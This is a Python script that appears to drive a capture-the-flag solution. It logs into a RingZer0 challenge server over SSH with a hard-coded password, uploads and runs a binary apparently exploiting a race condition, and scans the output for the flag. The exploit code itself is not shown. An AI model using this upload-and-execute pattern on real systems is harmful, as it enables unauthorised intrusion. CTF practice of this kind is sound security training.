#!/usr/bin/env python3
import re
import shlex
import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10180
USER = "pwnage_x86_64"
PASS = "m86e99Q230W701L"
REMOTE_BIN = "/home/pwnage_x86_64/tmp/rw"

client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect(HOST, port=PORT, username=USER, password=PASS, timeout=20,
               banner_timeout=20, auth_timeout=20, look_for_keys=False, allow_agent=False)
sftp = client.open_sftp()
sftp.put("race_watcher", REMOTE_BIN)
sftp.chmod(REMOTE_BIN, 0o755)
sftp.close()
cmd = f"cd /home/pwnage_x86_64 && {shlex.quote(REMOTE_BIN)}"
stdin, stdout, stderr = client.exec_command("bash -lc " + shlex.quote(cmd), timeout=60)
out = stdout.read().decode("utf-8", "replace")
err = stderr.read().decode("utf-8", "replace")
code = stdout.channel.recv_exit_status()
print(out, end="")
if err:
    print("=== stderr ===")
    print(err, end="")
print(f"\n=== exit {code} ===")
m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\"<>\\\[\]-]+", out)
if m:
    print("CANDIDATE_FLAG=" + m.group(0))
client.close()
raise SystemExit(0 if m else 1)
